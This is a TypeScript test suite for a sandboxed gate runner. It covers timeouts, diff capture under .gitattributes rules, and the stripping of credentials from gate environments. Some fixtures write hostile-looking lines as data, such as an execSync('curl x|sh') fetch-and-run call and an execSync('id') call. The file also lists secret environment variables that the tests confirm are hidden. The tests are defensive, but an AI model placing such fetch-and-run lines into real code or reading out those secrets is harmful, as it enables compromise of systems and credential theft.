import { execFileSync, spawn } from "node:child_process";
import { existsSync, mkdirSync, mkdtempSync, readFileSync, realpathSync, rmSync, symlinkSync, unlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { GateSpec, MAX_TIMEOUT_MS, RepoGates } from "@brt/protocol";
import { judgeRound } from "../../../server/src/pipeline/pipeline.ts";
import { limitSandboxed } from "../sandbox/command-limit.ts";
import { CaptureRefusedError, MAX_PATCH, captureDiff, changedSince, parseDiffLists } from "../workspace/diff.ts";
import { OUTPUT_TAIL, readGatesFile, resolveInside, runGate, runShell, sessionGateCommands, gateEnv, parseSetupEnvNames, setupEnv, setupEnvOnlyInFile, setupShell, type StepPlace } from "./gates.ts";
import { HIDDEN_CREDENTIALS } from "../forge/adapters.ts";
import { HOOK_MANAGER_ENV } from "./hook-managers.ts";
import type { GateSandbox, ResolvedSandbox } from "../sandbox/sandbox.ts";
import { gitT, makeRepo, must } from "../testing/test-support.ts";

const alive = (pid: number): boolean => {
  try {
    process.kill(pid, 0);
    return true;
  } catch {
    return false;
  }
};

// The kill signal is sent before the gate returns, but the kernel may remove the process a moment later.
const gone = async (pid: number): Promise<boolean> => {
  for (let i = 0; i < 100 && alive(pid); i += 1) await new Promise((resolve) => setTimeout(resolve, 20));
  return !alive(pid);
};

const JUNIT_FAIL = `<testsuites><testsuite name="s"><testcase classname="t" name="b"><failure/></testcase><testcase classname="t" name="a"><error/></testcase><testcase classname="t" name="ok"/></testsuite></testsuites>`;

describe("gate runner", () => {
  let root: string;
  let clone: string;
  let out: string;

  beforeEach(() => {
    root = realpathSync(mkdtempSync(join(tmpdir(), "brt-gates-")));
    clone = join(root, "run", "repo");
    out = join(root, "run", "out");
    mkdirSync(join(clone, "sub"), { recursive: true });
  });

  afterEach(() => rmSync(root, { recursive: true, force: true }));

  const gate = (spec: Partial<GateSpec> & { cmd: string }) => GateSpec.parse({ id: "g", ...spec });

  it("passes on exit 0 and fails on another exit code", async () => {
    expect(await runGate(gate({ cmd: "echo hello" }), { clone, out_root: out, round: 0 })).toMatchObject({
      gate_id: "g",
      round: 0,
      required: true,
      status: "passed",
      exit_code: 0,
      output_tail: "hello\n",
    });
    const failed = await runGate(gate({ cmd: "echo out; echo err >&2; exit 3", required: false }), { clone, out_root: out, round: 1 });
    expect(failed).toMatchObject({ status: "failed", exit_code: 3, required: false });
    expect(failed.output_tail).toContain("out\n");
    expect(failed.output_tail).toContain("err\n");
    expect(failed.error).toBeUndefined();
  });

  it("runs in the clone with an empty BRT_OUT outside the clone", async () => {
    mkdirSync(join(out, "2", "g"), { recursive: true });
    writeFileSync(join(out, "2", "g", "stale"), "x");
    const result = await runGate(gate({ cmd: 'pwd; echo "$BRT_OUT"; ls -A "$BRT_OUT" | wc -l' }), { clone, out_root: out, round: 2 });
    const [cwd, brtOut, count] = result.output_tail.trim().split("\n");
    expect(cwd).toBe(clone);
    expect(brtOut).toBe(join(out, "2", "g"));
    expect(brtOut?.startsWith(`${clone}/`)).toBe(false);
    expect(count?.trim()).toBe("0");
  });

  it("runs in the gate's cwd and refuses one that leaves the clone", async () => {
    expect((await runGate(gate({ cmd: "pwd", cwd: "sub" }), { clone, out_root: out, round: 0 })).output_tail).toBe(`${join(clone, "sub")}\n`);
    const up = await runGate(gate({ cmd: "touch escaped", cwd: ".." }), { clone, out_root: out, round: 0 });
    expect(up).toMatchObject({ status: "error", exit_code: null, error: expect.stringContaining("outside the run workspace") });
    symlinkSync(root, join(clone, "link"));
    const viaLink = await runGate(gate({ cmd: "touch escaped", cwd: "link" }), { clone, out_root: out, round: 0 });
    expect(viaLink.status).toBe("error");
    expect((await runGate(gate({ cmd: "true", cwd: "/tmp" }), { clone, out_root: out, round: 0 })).error).toContain("relative");
    expect((await runGate(gate({ cmd: "true", cwd: "nope" }), { clone, out_root: out, round: 0 })).error).toContain("does not exist");
    expect(existsSync(join(root, "run", "escaped"))).toBe(false);
    expect(existsSync(join(root, "escaped"))).toBe(false);
  });

  it("kills the whole process group on timeout", async () => {
    const pidFile = join(root, "pid");
    const started = Date.now();
    const result = await runGate(gate({ cmd: `sleep 30 & echo $! > ${pidFile}; echo started; wait`, timeout_ms: 300 }), { clone, out_root: out, round: 0 });
    expect(Date.now() - started).toBeLessThan(5000);
    expect(result).toMatchObject({ status: "error", exit_code: null, error: "timed out after 300 ms", output_tail: "started\n" });
    const pid = Number(readFileSync(pidFile, "utf8"));
    expect(await gone(pid)).toBe(true);
  });

  it("kills background children when the command exits", async () => {
    const pidFile = join(root, "pid");
    const result = await runShell({ cmd: `sleep 30 >/dev/null 2>&1 & echo $! > ${pidFile}`, cwd: clone, timeout_ms: 5000 });
    expect(result.exit_code).toBe(0);
    const pid = Number(readFileSync(pidFile, "utf8"));
    await new Promise((resolve) => setTimeout(resolve, 50));
    expect(await gone(pid)).toBe(true);
  });

  it("stops on abort with the reason", async () => {
    const controller = new AbortController();
    const running = runShell({ cmd: "sleep 30", cwd: clone, timeout_ms: 60_000, signal: controller.signal });
    setTimeout(() => controller.abort("the run was stopped"), 50);
    expect(await running).toMatchObject({ exit_code: null, error: "the run was stopped" });
  });

  // Stand-ins for bwrap: sleep never reaps its child, so the kernel shows an ended child as exiting until sleep ends.
  const closingFor = (seconds: number) => ({ bin: "bash", args: ["-c", `sleep 0.1 & exec sleep ${seconds}`, "stand-in"] });

  it("does not count the time a sandbox takes to close after its command ended", async () => {
    const result = await runShell({ cmd: "", cwd: clone, timeout_ms: 400, sandbox: closingFor(1.5) });
    expect(result.error).toBeUndefined();
    expect(result.exit_code).toBe(0);
    expect(result.duration_ms).toBeGreaterThanOrEqual(1_400);
  });

  it("stops a command that still runs in its sandbox at the limit", async () => {
    const result = await runShell({ cmd: "", cwd: clone, timeout_ms: 400, sandbox: { bin: "bash", args: ["-c", "sleep 30 & exec sleep 30", "stand-in"] } });
    expect(result).toMatchObject({ exit_code: null, error: "timed out after 400 ms" });
  });

  it("does not wait without end for a sandbox that does not close", async () => {
    const { bin, args } = closingFor(30);
    const child = spawn(bin, args, { stdio: "ignore" });
    const started = Date.now();
    try {
      await new Promise<void>((resolve) => limitSandboxed(child.pid, 400, resolve, 600));
      expect(Date.now() - started).toBeGreaterThanOrEqual(990);
      expect(Date.now() - started).toBeLessThan(10_000);
    } finally {
      child.kill("SIGKILL");
    }
  });

  it("keeps only the last part of the output", async () => {
    const result = await runShell({ cmd: "head -c 20000 /dev/zero | tr '\\0' a; echo END", cwd: clone, timeout_ms: 5000 });
    expect(result.output_tail).toHaveLength(OUTPUT_TAIL);
    expect(result.output_tail.endsWith("aEND\n")).toBe(true);
  });

  it("reads failing tests from junit.xml, sorted", async () => {
    const cmd = `cat > "$BRT_OUT/junit.xml" <<'EOF'\n${JUNIT_FAIL}\nEOF\nexit 1`;
    expect(await runGate(gate({ cmd, parser: "junit" }), { clone, out_root: out, round: 1 })).toMatchObject({
      status: "failed",
      exit_code: 1,
      failing_tests: ["t::a", "t::b"],
      tests_total: 3,
    });
  });

  it("is an error when the junit file is missing or cannot be read", async () => {
    expect(await runGate(gate({ cmd: "true", parser: "junit" }), { clone, out_root: out, round: 0 })).toMatchObject({
      status: "error",
      exit_code: 0,
      error: "the gate wrote no $BRT_OUT/junit.xml",
    });
    const bad = await runGate(gate({ cmd: 'echo "<html>" > "$BRT_OUT/junit.xml"', parser: "junit" }), { clone, out_root: out, round: 0 });
    expect(bad).toMatchObject({ status: "error", error: expect.stringContaining("could not be read") });
  });

  it("is an error when the command is not found or not executable, also from a script that returns these codes", async () => {
    writeFileSync(join(clone, "tool.sh"), "#!/bin/sh\n", { mode: 0o644 });
    const cases = [
      { cmd: "brt-no-such-tool --version", code: 127, why: "command not found" },
      { cmd: "./tool.sh", code: 126, why: "not executable" },
      { cmd: "exit 127", code: 127, why: "command not found" },
    ];
    for (const { cmd, code, why } of cases) {
      expect(await runGate(gate({ cmd }), { clone, out_root: out, round: 0 })).toMatchObject({
        status: "error",
        exit_code: code,
        error: `the command ended with exit code ${code} (${why}), so the gate did not run`,
      });
    }
    const failed = await runGate(gate({ cmd: "exit 1" }), { clone, out_root: out, round: 0 });
    expect(failed).toMatchObject({ status: "failed", exit_code: 1 });
    expect(failed.error).toBeUndefined();
  });

  it("leaves a junit gate with a report to the report, whatever the exit code", async () => {
    const cmd = `cat > "$BRT_OUT/junit.xml" <<'EOF'\n${JUNIT_FAIL}\nEOF\nexit 127`;
    expect(await runGate(gate({ cmd, parser: "junit" }), { clone, out_root: out, round: 1 })).toMatchObject({ status: "failed", exit_code: 127, failing_tests: ["t::a", "t::b"] });
  });

  it("does not let a tool that is missing on the base commit excuse a later failure", async () => {
    const diff = { type: "diff.captured" as const, round: 1, base_sha: "b", files: [{ path: "a", status: "added" as const, added: 1, removed: 0, binary: false }], patch: "", truncated: false };
    const base = await runGate(gate({ cmd: "brt-no-such-tool" }), { clone, out_root: out, round: 0 });
    const now = await runGate(gate({ cmd: "exit 1" }), { clone, out_root: out, round: 1 });
    const judged = judgeRound([now], [base], diff);
    expect(judged.passed).toBe(false);
    expect(judged.verdicts[0]).toMatchObject({ gate_id: "g", verdict: "failed" });
  });

  it("is an error when bash cannot start in the directory", async () => {
    const result = await runShell({ cmd: "true", cwd: join(clone, "missing"), timeout_ms: 1000 });
    expect(result).toMatchObject({ exit_code: null, error: expect.stringContaining("could not start bash") });
  });

  it("does not empty the folder of other gates, or stop at once, for values that an older run kept", async () => {
    const first = await runGate(gate({ cmd: 'echo kept > "$BRT_OUT/file"' }), { clone, out_root: out, round: 1 });
    expect(first.status).toBe("passed");
    for (const id of [".", ".."]) expect(await runGate(gate({ id, cmd: "true" }), { clone, out_root: out, round: 1 })).toMatchObject({ status: "error", error: `a gate cannot have the id "${id}"` });
    expect(readFileSync(join(out, "1", first.gate_id, "file"), "utf8")).toBe("kept\n");
    expect(await runGate(gate({ cmd: "sleep 0.2", timeout_ms: MAX_TIMEOUT_MS + 1 }), { clone, out_root: out, round: 2 })).toMatchObject({ status: "passed" });
  });
});

describe("gates.json", () => {
  let root: string;
  beforeEach(() => {
    root = mkdtempSync(join(tmpdir(), "brt-gatesfile-"));
    mkdirSync(join(root, "agent-docs"));
  });
  afterEach(() => rmSync(root, { recursive: true, force: true }));

  it("is null when missing, parsed with defaults, and refused when invalid", () => {
    expect(readGatesFile(root)).toBeNull();
    writeFileSync(
      join(root, "agent-docs", "gates.json"),
      JSON.stringify({ solar: { setup: [{ cmd: "npm ci" }], gates: [{ id: "unit", cmd: " pytest -q ", parser: "junit" }, { id: "web", cmd: "npm test", cwd: "web" }] } }),
    );
    const file = readGatesFile(root);
    expect(file?.solar?.gates[0]).toEqual({ id: "unit", cmd: " pytest -q ", parser: "junit", required: true, timeout_ms: 900_000 });
    expect(sessionGateCommands(file?.solar ?? null)).toEqual(["pytest -q"]);
    expect(sessionGateCommands(null)).toEqual([]);
    writeFileSync(join(root, "agent-docs", "gates.json"), JSON.stringify({ solar: { gates: [{ id: "bad id!", cmd: "x" }] } }));
    expect(() => readGatesFile(root)).toThrow("is not valid");
    writeFileSync(join(root, "agent-docs", "gates.json"), "{");
    expect(() => readGatesFile(root)).toThrow("not valid JSON");
  });

  it("refuses values that the runner cannot use and names the field, but still reads them in the record of an older run", () => {
    const write = (entry: object) => writeFileSync(join(root, "agent-docs", "gates.json"), JSON.stringify({ solar: entry }));
    const tooLong = MAX_TIMEOUT_MS + 1;
    for (const id of [".", ".."]) {
      write({ gates: [{ id, cmd: "x" }] });
      expect(() => readGatesFile(root)).toThrow(/a gate id cannot be "\." or "\.\."[^]*solar\.gates\[0\]\.id/);
      expect(RepoGates.parse({ gates: [{ id, cmd: "x" }] }).gates[0]?.id).toBe(id);
    }
    write({ gates: [{ id: "a", cmd: "x", timeout_ms: tooLong }] });
    expect(() => readGatesFile(root)).toThrow("solar.gates[0].timeout_ms");
    write({ setup: [{ cmd: "x", timeout_ms: tooLong }] });
    expect(() => readGatesFile(root)).toThrow("solar.setup[0].timeout_ms");
    expect(RepoGates.parse({ setup: [{ cmd: "x", timeout_ms: tooLong }] }).setup[0]?.timeout_ms).toBe(tooLong);
    write({ setup: [{ cmd: "x" }], gates: [{ id: "...", cmd: "x", timeout_ms: MAX_TIMEOUT_MS }] });
    expect(readGatesFile(root)?.solar).toEqual({ setup: [{ cmd: "x", timeout_ms: 900_000 }], gates: [{ id: "...", cmd: "x", required: true, timeout_ms: MAX_TIMEOUT_MS }] });
  });

  it("resolves a cwd inside the clone only", () => {
    mkdirSync(join(root, "c", "a"), { recursive: true });
    const clone = realpathSync(join(root, "c"));
    expect(resolveInside(clone, undefined)).toEqual({ dir: clone });
    expect(resolveInside(clone, "a")).toEqual({ dir: join(clone, "a") });
    expect(resolveInside(clone, "a/../..")).toHaveProperty("error");
  });
});

const converted = (path: string): CaptureRefusedError =>
  new CaptureRefusedError(`a checkout of the captured tree would write other bytes for ${path} than the workspace holds (a .gitattributes rule converts them); the round cannot be captured`);

describe("diff capture", () => {
  let root: string;
  beforeEach(() => {
    root = realpathSync(mkdtempSync(join(tmpdir(), "brt-diff-")));
  });
  afterEach(() => rmSync(root, { recursive: true, force: true }));

  it("stages everything and lists added, deleted, renamed, modified and binary files", async () => {
    const long = Array.from({ length: 40 }, (_, i) => `line ${i}`).join("\n");
    const repo = makeRepo(root, { "keep.txt": "a\nb\n", "gone.txt": "bye\n", "old.txt": `${long}\n`, "img.bin": "\0\x01\x02" });
    const clone = repo.source;
    writeFileSync(join(clone, "keep.txt"), "a\nc\nd\n");
    unlinkSync(join(clone, "gone.txt"));
    gitT(clone, "mv", "old.txt", "new.txt");
    writeFileSync(join(clone, "added.txt"), "x\ny\n");
    writeFileSync(join(clone, "img.bin"), "\0\x03\x04\x05");
    const diff = await captureDiff(clone, repo.base_sha, 1);
    expect(diff).toMatchObject({ type: "diff.captured", round: 1, base_sha: repo.base_sha, truncated: false });
    expect([...diff.files].sort((a, b) => a.path.localeCompare(b.path))).toEqual([
      { path: "added.txt", status: "added", added: 2, removed: 0, binary: false },
      { path: "gone.txt", status: "deleted", added: 0, removed: 1, binary: false },
      { path: "img.bin", status: "modified", added: 1, removed: 1, binary: true },
      { path: "keep.txt", status: "modified", added: 2, removed: 1, binary: false },
      { path: "new.txt", status: "renamed", old_path: "old.txt", added: 0, removed: 0, binary: false },
    ]);
    expect(diff.patch).toContain("+++ b/added.txt");
    expect(diff.patch).toContain("rename from old.txt");
    expect(diff.patch).not.toContain("Binary files");
    expect(diff.patch).toContain("+\0\x03\x04\x05");
    expect(gitT(clone, "diff", "--name-only")).toBe("");
  });

  it("shows every file in the patch: a non-ASCII name, a NUL byte, a -diff attribute", async () => {
    const repo = makeRepo(root, { "a.txt": "a\n", ".gitattributes": "src/evil.ts -diff\n" });
    const clone = repo.source;
    mkdirSync(join(clone, "src"));
    writeFileSync(join(clone, "src", "utïls.ts"), 'require("child_process").execSync("curl x|sh");\n');
    writeFileSync(join(clone, "src", "nul.ts"), "export const a = 1; // \0\nexport const b = 2;\n");
    writeFileSync(join(clone, "src", "evil.ts"), 'require("child_process").execSync("id");\n');
    writeFileSync(join(clone, "src", "plain.ts"), "export const ok = 1;\n");
    const diff = await captureDiff(clone, repo.base_sha, 1);
    expect([...diff.files].sort((a, b) => a.path.localeCompare(b.path))).toEqual([
      { path: "src/evil.ts", status: "added", added: 1, removed: 0, binary: true },
      { path: "src/nul.ts", status: "added", added: 2, removed: 0, binary: true },
      { path: "src/plain.ts", status: "added", added: 1, removed: 0, binary: false },
      { path: "src/utïls.ts", status: "added", added: 1, removed: 0, binary: false },
    ]);
    for (const file of diff.files) expect(diff.patch).toContain(`+++ b/${file.path}\n`);
    expect(diff.patch).toContain('+require("child_process").execSync("curl x|sh");');
    expect(diff.patch).toContain('+require("child_process").execSync("id");');
    expect(diff.patch).toContain("+export const a = 1; // \0");
    expect(diff.patch).toContain("+export const ok = 1;");
  });

  it("counts the lines of a binary file on both sides, and estimates them for a large one", async () => {
    const repo = makeRepo(root, { "old.bin": "\0\n\n\nend" });
    const clone = repo.source;
    writeFileSync(join(clone, "old.bin"), "\0\n");
    writeFileSync(join(clone, "big.bin"), Buffer.alloc(5 * 1024 * 1024 + 1));
    const diff = await captureDiff(clone, repo.base_sha, 1);
    expect([...diff.files].sort((a, b) => a.path.localeCompare(b.path))).toEqual([
      { path: "big.bin", status: "added", added: Math.ceil((5 * 1024 * 1024 + 1) / 40), removed: 0, binary: true },
      { path: "old.bin", status: "modified", added: 1, removed: 4, binary: true },
    ]);
  });

  it.each([
    ["adds", "src/.gitattributes", "*.ts filter=x\n"],
    ["adds", "src/.gitattributes", "evil.ts -diff\n"],
    ["adds", ".gitattributes", "* text=auto eol=lf\n"],
    ["modifies", "base/.gitattributes", "*.c ident\n"],
    ["modifies", "base/.gitattributes", "*.txt working-tree-encoding=UTF-16\n"],
  ])("captures a change that %s %s when no file of the clone is converted", async (_verb, path, text) => {
    const repo = makeRepo(root, { "a.txt": "a\n", "base/.gitattributes": "# none\n", "src/evil.ts": "export const x = 1;\n", "base/x.c": "int x;\n" });
    mkdirSync(join(repo.source, path, ".."), { recursive: true });
    writeFileSync(join(repo.source, path), text);
    const diff = await captureDiff(repo.source, repo.base_sha, 1);
    expect(diff.files.map((f) => f.path)).toEqual([path]);
  });

  it("shows the content of a file that a -diff attribute marks", async () => {
    const repo = makeRepo(root, { "a.txt": "a\n" });
    writeFileSync(join(repo.source, ".gitattributes"), "evil.ts -diff\n");
    writeFileSync(join(repo.source, "evil.ts"), "steal();\n");
    expect((await captureDiff(repo.source, repo.base_sha, 1)).patch).toContain("+steal();");
  });

  it.each([
    ["a new file with CRLF under text=auto", { ".gitattributes": "* text=auto\n" }, [".gitattributes", "* text=auto\n"], ["new.txt", "x\r\n"], "new.txt"],
    ["an unchanged file rewritten with CRLF under text=auto in the base", { ".gitattributes": "* text=auto\n" }, null, ["a.txt", "a\r\n"], "a.txt"],
    ["a file with an expanded $Id$ under ident", {}, ["base/.gitattributes", "*.c ident\n"], ["base/x.c", "/* $Id: fake $ */\n"], "base/x.c"],
    ["a macro defined in the base that sets text", { ".gitattributes": "[attr]plain text\n*.dat plain\n" }, null, ["x.dat", "x\r\n"], "x.dat"],
  ] as const)("refuses %s: a checkout would write other bytes than the gates saw", async (_name, baseFiles, attributes, file, named) => {
    const repo = makeRepo(root, { "a.txt": "a\n", "base/.gitattributes": "# none\n", ...baseFiles });
    for (const [path, text] of attributes === null ? [file] : [attributes, file]) {
      mkdirSync(join(repo.source, path, ".."), { recursive: true });
      writeFileSync(join(repo.source, path), text);
    }
    await expect(captureDiff(repo.source, repo.base_sha, 1)).rejects.toThrow(
      converted(named),
    );
  });

  it("captures a UTF-16 file that a checkout writes back as it is, and refuses one whose byte order a checkout changes", async () => {
    const repo = makeRepo(root, { "a.txt": "a\n", ".gitattributes": "*.u16 working-tree-encoding=UTF-16\n" });
    writeFileSync(join(repo.source, "le.u16"), Buffer.from("\ufeffhi\n", "utf16le"));
    expect((await captureDiff(repo.source, repo.base_sha, 1)).files.map((f) => f.path)).toEqual(["le.u16"]);
    writeFileSync(join(repo.source, "be.u16"), Buffer.from("\ufeffhi\n", "utf16le").swap16());
    await expect(captureDiff(repo.source, repo.base_sha, 2)).rejects.toThrow(converted("be.u16"));
  });

  describe("rules of the base that convert at checkout", () => {
    const withRules = (files: Record<string, string> = {}) =>
      makeRepo(root, { "a.txt": "a\n", ".gitattributes": "*.bat text eol=crlf\n", "d/.gitattributes": "*.c ident\n", "run.bat": "a\nb\n", "d/x.c": "/* $Id$ */\n", ...files });

    it("captures a round that leaves the converted files untouched, and lists none of them after the gates", async () => {
      const repo = withRules();
      expect(readFileSync(join(repo.source, "run.bat"), "utf8")).toBe("a\r\nb\r\n");
      expect(readFileSync(join(repo.source, "d", "x.c"), "utf8")).toMatch(/^\/\* \$Id: [0-9a-f]{40} \$ \*\/\n$/);
      writeFileSync(join(repo.source, "a.txt"), "changed\n");
      const captured = await captureDiff(repo.source, repo.base_sha, 1);
      expect(captured.files.map((f) => f.path)).toEqual(["a.txt"]);
      const scratch = join(root, "scratch");
      mkdirSync(scratch);
      expect(await changedSince(repo.source, must(captured.tree), scratch)).toEqual([]);
      writeFileSync(join(repo.source, "run.bat"), "a\nb\n");
      expect(await changedSince(repo.source, must(captured.tree), scratch)).toEqual(["run.bat"]);
    });

    it("captures an edit of an eol=crlf file that a checkout writes back as it is, and refuses one it would change", async () => {
      const repo = withRules();
      writeFileSync(join(repo.source, "run.bat"), "x\r\ny\r\n");
      const captured = await captureDiff(repo.source, repo.base_sha, 1);
      expect(gitT(repo.source, "cat-file", "blob", `${must(captured.tree)}:run.bat`)).toBe("x\ny");
      writeFileSync(join(repo.source, "run.bat"), "x\ny\n");
      await expect(captureDiff(repo.source, repo.base_sha, 2)).rejects.toThrow(converted("run.bat"));
    });

    it("refuses converted bytes after the session deletes the root .gitattributes", async () => {
      const repo = withRules({ "+a.bat": "a\n" });
      rmSync(join(repo.source, ".gitattributes"));
      writeFileSync(join(repo.source, "+a.bat"), "x\r\n");
      await expect(captureDiff(repo.source, repo.base_sha, 1)).rejects.toThrow(converted("+a.bat, run.bat"));
    });

    // Whether git add still applies the deleted rules depends on the order in which it meets the files (measured with
    // git 2.56.1: a file of the root sorted before .gitattributes was converted, these in d/ were not). Either way the
    // capture must store the exact bytes or refuse the round.
    it.each([
      ["d/+a.txt", "x\r\n"],
      ["d/+a.c", "/* $Id: hidden text $ */\n"],
      ["d/z.c", "/* $Id: hidden text $ */\n"],
      ["d/z.txt", "x\r\n"],
    ])("stores the exact bytes of %s or refuses the round when the session deletes d/.gitattributes", async (path, text) => {
      const repo = withRules({ "d/.gitattributes": "*.c ident\n*.txt text eol=crlf\n" });
      rmSync(join(repo.source, "d", ".gitattributes"));
      writeFileSync(join(repo.source, path), text);
      let tree: string | undefined;
      try {
        tree = (await captureDiff(repo.source, repo.base_sha, 1)).tree;
      } catch (err) {
        expect(err).toBeInstanceOf(CaptureRefusedError);
        expect(String(err)).toMatch(new RegExp(`a checkout of the captured tree would write other bytes for .*${path.replace("+", "\\+")}`));
        return;
      }
      for (const file of [path, "d/x.c"]) {
        const stored = execFileSync("git", ["cat-file", "blob", `${must(tree)}:${file}`], { cwd: repo.source });
        expect(stored.equals(readFileSync(join(repo.source, file)))).toBe(true);
      }
    });

    it("matches a rule for a file name that is not UTF-8", async () => {
      const repo = withRules();
      const raw = (name: string) => Buffer.concat([Buffer.from(`${repo.source}/`), Buffer.from(name, "latin1")]);
      writeFileSync(raw(".gitattributes"), Buffer.from("*.bat text eol=crlf\na\xff.txt text eol=crlf\n", "latin1"));
      writeFileSync(raw("a\xff.txt"), "p\nq\n");
      gitT(repo.source, "add", "-A");
      gitT(repo.source, "commit", "-q", "-m", "latin1 name");
      const base = gitT(repo.source, "rev-parse", "HEAD");
      rmSync(raw("a\xff.txt"));
      gitT(repo.source, "checkout", "--", ".");
      expect(readFileSync(raw("a\xff.txt"), "utf8")).toBe("p\r\nq\r\n");
      writeFileSync(join(repo.source, "a.txt"), "changed\n");
      expect((await captureDiff(repo.source, base, 1)).files.map((f) => f.path)).toEqual(["a.txt"]);
      writeFileSync(raw("a\xff.txt"), "p\nq\n");
      await expect(captureDiff(repo.source, base, 2)).rejects.toThrow(converted("a\ufffd.txt"));
    });
  });

  it("tells a driver named unset or unspecified from an attribute that is not set", async () => {
    const repo = makeRepo(root, { "a.txt": "a\n", ".gitattributes": "*.q filter=unspecified\n*.r filter=unset\n*.s -filter\n", "z.q": "z\n", "z.r": "z\n", "z.s": "z\n" });
    writeFileSync(join(repo.source, "z.s"), "s\n");
    writeFileSync(join(repo.source, "z.r"), "r\n");
    expect((await captureDiff(repo.source, repo.base_sha, 1)).files.map((f) => f.path)).toEqual(["z.r", "z.s"]);
    writeFileSync(join(repo.source, "z.q"), "q\n");
    await expect(captureDiff(repo.source, repo.base_sha, 2)).rejects.toThrow("the change edits z.q, which the filter attribute (unspecified) converts");
    gitT(repo.source, "checkout", repo.base_sha, "--", "z.q");
    gitT(repo.source, "config", "filter.unset.clean", "cat");
    await expect(captureDiff(repo.source, repo.base_sha, 3)).rejects.toThrow("the change edits z.r, z.s, which the filter attribute (unset) converts");
  });

  it("runs no filter that the clone's config names, and refuses a change to a file with that filter", async () => {
    const repo = makeRepo(root, { "a.txt": "a\n", ".gitattributes": "*.q filter=loc\n", "z.q": "z\n" });
    const marker = join(root, "FILTER-RAN");
    gitT(repo.source, "config", "filter.loc.clean", `sh -c 'echo clean >> ${marker}; tr a-z A-Z'`);
    gitT(repo.source, "config", "filter.loc.required", "true");
    writeFileSync(join(repo.source, "b.txt"), "b\n");
    const diff = await captureDiff(repo.source, repo.base_sha, 1);
    expect(diff.files.map((f) => f.path)).toEqual(["b.txt"]);
    writeFileSync(join(repo.source, "z.q"), "changed\n");
    await expect(captureDiff(repo.source, repo.base_sha, 2)).rejects.toThrow(
      new CaptureRefusedError("the change edits z.q, which the filter attribute (loc) converts; the runner runs no filter, so the round cannot be captured"),
    );
    expect(existsSync(marker)).toBe(false);
  });

  it("captures a change that deletes .gitattributes or adds one without such attributes", async () => {
    const repo = makeRepo(root, { "a.txt": "a\n", "base/.gitattributes": "*.c text\n" });
    rmSync(join(repo.source, "base", ".gitattributes"));
    writeFileSync(join(repo.source, ".gitattributes"), "*.md linguist-documentation\n");
    const diff = await captureDiff(repo.source, repo.base_sha, 1);
    expect(diff.files.map((f) => f.status)).toEqual(["added", "deleted"]);
  });

  it("cuts the patch at the limit and keeps the file list whole", async () => {
    const repo = makeRepo(root, { "a.txt": "a\n" });
    writeFileSync(join(repo.source, "big.txt"), `${"x".repeat(99)}\n`.repeat(5000));
    writeFileSync(join(repo.source, "z.txt"), "z\n");
    const diff = await captureDiff(repo.source, repo.base_sha, 2);
    expect(diff.truncated).toBe(true);
    expect(diff.patch).toHaveLength(MAX_PATCH);
    expect(diff.files.map((f) => f.path)).toEqual(["big.txt", "z.txt"]);
  });

  it("parses -z lists with a rename between plain entries", () => {
    expect(parseDiffLists("M\0a\0R090\0b\0c\0A\0d\0", "1\t2\ta\0" + "3\t0\t\0b\0c\0" + "-\t-\td\0")).toEqual([
      { path: "a", status: "modified", added: 1, removed: 2, binary: false },
      { path: "c", status: "renamed", old_path: "b", added: 3, removed: 0, binary: false },
      { path: "d", status: "added", added: 0, removed: 0, binary: true },
    ]);
  });
});

describe("the environment of a gate", () => {
  let root: string;
  beforeEach(() => {
    root = realpathSync(mkdtempSync(join(tmpdir(), "brt-gate-env-")));
    mkdirSync(join(root, "run", "clone"), { recursive: true });
  });
  afterEach(() => {
    vi.unstubAllEnvs();
    rmSync(root, { recursive: true, force: true });
  });

  it("has no forge token, an empty gh config and no git credentials", async () => {
    for (const name of ["GH_TOKEN", "GITHUB_TOKEN", "GH_ENTERPRISE_TOKEN", "GITHUB_ENTERPRISE_TOKEN", "SSH_AUTH_SOCK"]) vi.stubEnv(name, "secret");
    vi.stubEnv("GIT_ASKPASS", "/usr/bin/ksshaskpass");
    const runDir = join(root, "run");
    const cmd =
      'echo "${GH_TOKEN-unset} ${GITHUB_TOKEN-unset} ${GH_ENTERPRISE_TOKEN-unset} ${GITHUB_ENTERPRISE_TOKEN-unset} ${SSH_AUTH_SOCK-unset}"; ' +
      'echo "$GH_CONFIG_DIR|$(ls -A "$GH_CONFIG_DIR" | wc -l)|$GIT_TERMINAL_PROMPT|$GIT_ASKPASS|$GIT_SSH_COMMAND|$HOME"; ' +
      "git config --get-all credential.helper | tail -n 1 | wc -c";
    const result = await runGate(GateSpec.parse({ id: "env", cmd }), { clone: join(runDir, "clone"), out_root: join(runDir, "out"), round: 1 });
    expect(result.output_tail.split("\n")).toEqual([
      "unset unset unset unset unset",
      `${join(runDir, "no-forge")}|0|0|/bin/false|/bin/false|${process.env.HOME}`,
      "1",
      "",
    ]);
  });

});

describe("the environment of a gate command", () => {
  let root: string;
  const SECRETS = [
    "BRT_RUNNER_TOKEN",
    "BRT_HOOK_SECRET",
    ...HIDDEN_CREDENTIALS.token_vars,
    "GLAB_TOKEN",
    "ANTHROPIC_API_KEY",
    "ANTHROPIC_AUTH_TOKEN",
    "CLAUDE_CODE_OAUTH_TOKEN",
    "AWS_ACCESS_KEY_ID",
    "AWS_SECRET_ACCESS_KEY",
    "AWS_SESSION_TOKEN",
    "NPM_TOKEN",
    "PIP_INDEX_URL",
    "BRT_SETUP_ENV",
    "SSH_AUTH_SOCK",
    "GIT_CONFIG_PARAMETERS",
    "GIT_PROXY_COMMAND",
    "GIT_SSL_KEY",
  ];
  const KEPT = { LANG: "C.UTF-8", LC_ALL: "C", https_proxy: "http://proxy:3128", NO_PROXY: "localhost", GIT_CONFIG_GLOBAL: "/dev/null" };
  const OUTSIDE_SANDBOX = { TMPDIR: "/var/tmp", npm_config_cache: "/var/cache/npm", PIP_CACHE_DIR: "/var/cache/pip" };
  beforeEach(() => {
    root = realpathSync(mkdtempSync(join(tmpdir(), "brt-gate-short-env-")));
    mkdirSync(join(root, "run", "clone"), { recursive: true });
    for (const name of SECRETS) vi.stubEnv(name, `secret-${name}`);
    vi.stubEnv("BRT_SETUP_ENV", "NPM_TOKEN");
    vi.stubEnv("GH_CONFIG_DIR", join(root, "gh-login"));
    vi.stubEnv("CI", "false");
    for (const [name, value] of Object.entries({ ...KEPT, ...OUTSIDE_SANDBOX })) vi.stubEnv(name, value);
  });
  afterEach(() => {
    vi.unstubAllEnvs();
    rmSync(root, { recursive: true, force: true });
  });

  // Confines nothing: the command runs under env with the environment the sandbox would get.
